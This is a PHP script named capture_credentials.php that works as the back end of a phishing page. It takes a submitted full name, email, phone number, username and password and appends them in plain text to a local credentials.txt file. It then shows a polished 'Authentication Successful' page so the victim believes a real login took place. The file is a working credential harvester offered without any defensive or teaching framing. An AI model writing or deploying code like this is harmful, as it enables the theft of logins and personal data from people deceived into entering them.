<?php
// capture_credentials.php

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $fullname = htmlspecialchars($_POST['fullname']);
    $email = htmlspecialchars($_POST['email']);
    $phone = htmlspecialchars($_POST['phone']);
    $username = htmlspecialchars($_POST['username']);
    $password = htmlspecialchars($_POST['password']);
    
    $timestamp = date("Y-m-d H:i:s");

    $data = "[$timestamp] Full Name: $fullname | Email: $email | Phone: $phone | Username: $username | Password: $password\n";

    file_put_contents('credentials.txt', $data, FILE_APPEND | LOCK_EX);

    echo '
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Authentication Successful</title>
        <link rel="preconnect" href="https://fonts.googleapis.com">
        <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
        <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600&display=swap" rel="stylesheet">
        <style>
            :root {
                --primary: #0a84ff;
                --primary-hover: #007aff;
                --bg-color: #09090b;
                --surface: rgba(24, 24, 27, 0.7);
                --border: rgba(255, 255, 255, 0.08);
                --text-main: #f4f4f5;
                --text-muted: #a1a1aa;
            }

            * {
                box-sizing: border-box;
                margin: 0;
                padding: 0;
            }

            body {
                font-family: \'Inter\', sans-serif;
                background-color: var(--bg-color);
                background-image: 
                    radial-gradient(circle at 15% 50%, rgba(10, 132, 255, 0.12), transparent 25%),
                    radial-gradient(circle at 85% 30%, rgba(94, 92, 230, 0.12), transparent 25%);
                background-size: cover;
                background-position: center;
                background-attachment: fixed;
                color: var(--text-main);
                display: flex;
                justify-content: center;
                align-items: center;
                min-height: 100vh;
                padding: 20px;
            }

            .container-wrapper {
                width: 100%;
                max-width: 340px;
                animation: fadeIn 0.6s ease-out;
            }

            @keyframes fadeIn {
                from { opacity: 0; transform: translateY(15px); }
                to { opacity: 1; transform: translateY(0); }
            }

            .container {
                background: var(--surface);
                backdrop-filter: blur(24px);
                -webkit-backdrop-filter: blur(24px);
                border: 1px solid var(--border);
                border-radius: 16px;
                padding: 28px 24px;
                box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.5), 0 0 0 1px rgba(255,255,255,0.02) inset;
                text-align: center;
            }

            .icon-success {
                font-size: 32px;
                margin-bottom: 12px;
            }

            h1 {
                font-size: 18px;
                font-weight: 600;
                letter-spacing: -0.5px;
                margin-bottom: 6px;
                color: #32d74b;
            }

            p {
                font-size: 13px;
                color: var(--text-muted);
                line-height: 1.5;
                margin-bottom: 24px;
            }

            button {
                width: 100%;
                padding: 12px;
                background: linear-gradient(135deg, var(--primary), #0056b3);
                color: white;
                border: none;
                border-radius: 6px;
                font-size: 14px;
                font-weight: 600;
                cursor: pointer;
                transition: all 0.3s ease;
                box-shadow: 0 4px 12px rgba(10, 132, 255, 0.25);
                position: relative;
                overflow: hidden;
            }

            button::after {
                content: \'\';
                position: absolute;
                top: 0;
                left: -100%;
                width: 100%;
                height: 100%;
                background: linear-gradient(90deg, transparent, rgba(255,255,255,0.2), transparent);
                transition: all 0.4s ease;
            }

            button:hover::after {
                left: 100%;
            }

            button:hover {
                transform: translateY(-1px);
                box-shadow: 0 6px 16px rgba(10, 132, 255, 0.35);
            }

            button:active {
                transform: translateY(1px);
            }
        </style>
    </head>
    <body>

    <div class="container-wrapper">
        <div class="container">
            <div class="icon-success">&#x2705;</div>
            <h1>Authentication Successful</h1>
            <p>Your secure session has been initiated and your details have been recorded.</p>
            <button onclick="window.location.href=\'index.html\'">Return to Portal</button>
        </div>
    </div>

    </body>
    </html>
    ';
} else {
    echo "Invalid request.";
}
?>
